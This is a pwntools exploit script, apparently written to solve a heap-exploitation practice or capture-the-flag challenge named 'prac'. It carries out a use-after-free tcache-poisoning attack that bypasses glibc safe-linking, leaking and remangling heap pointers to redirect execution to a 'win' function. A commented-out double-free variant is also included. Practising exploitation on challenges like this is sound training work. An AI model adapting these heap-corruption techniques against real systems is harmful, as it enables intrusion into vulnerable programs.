#!/usr/bin/python3
from pwn import *

context.arch = 'amd64'
exe = './prac'

if args.REMOTE:
    p = remote('xxxx', 3003)   
else:
    p = process(exe)



context.terminal = ['tmux', 'splitw', '-h']
l = context.binary = ELF(exe, checksec=False)
# gadget = lambda x: p64(next(l.search(asm(x, os='linux', arch=l.arch))))
# libc = ELF('libc.so.6')


def make(ID, name):
    p.sendlineafter(b'> ', b'm')
    p.sendlineafter(b'ID: ', str(ID).encode())
    p.sendlineafter(b'16):', name)

def kill(ID):
    p.sendlineafter(b'> ', b'k')
    p.sendlineafter(b'ID: ', str(ID).encode())

def name(ID, name):
    p.sendlineafter(b'> ', b'n')
    p.sendlineafter(b'ID: ', str(ID).encode())
    p.sendlineafter(b'16):', name)

def view(ID):
    p.sendlineafter(b'> ', b'v')
    p.sendlineafter(b'ID: ', str(ID).encode())

def hint(ID):
    p.sendlineafter(b'> ', b'h')
    p.sendlineafter(b'ID: ', str(ID).encode())

def leave():
    p.sendlineafter(b'> ', b'q')



def demangle(leak, base):
    return leak ^ base

def mangle(val, base):
    return base ^ val




######### DOUBLE FREE ################

# make(0, b'AAAABBBB')
# make(1, b'CCCCDDDD')
# make(2, b'EEEEFFFF')


# kill(0)
# kill(1)
# kill(2)

# name(1, b'CCCCCCCCCCCC')
# kill(1)

# view(0)
# p.recvuntil(b'Name: ')
# secret = u64(p.recvline().strip().ljust(8, b'\x00'))
# print(hex(secret))

# make(3, p64(0x404060 ^ secret))
# make(4, b'ZZZZZZ')
# make(5, b'mmmmmm')


# payload = p64(l.symbols['win'])
# make(6, payload)


# p.sendlineafter(b'> ', b'm')
# p.sendlineafter(b'ID: ', b'9')



######### USE AFTER FREE ################



make(0, b'AAAABBBB')
make(1, b'CCCCDDDD')

kill(0)
kill(1)


view(1)
p.recvuntil(b'Name: ')
safe_leak = u64(p.recvline().strip().ljust(8, b'\x00'))


view(0)
p.recvuntil(b'Name: ')
base = u64(p.recvline().strip().ljust(8, b'\x00'))


target = demangle(safe_leak, base) + 0x10


target = mangle(target, base)
name(1, p64(target))

make(3, b'CCCCDDDD')
payload = p64(l.symbols['win'])
make(4, payload)


hint(0)

p.interactive()

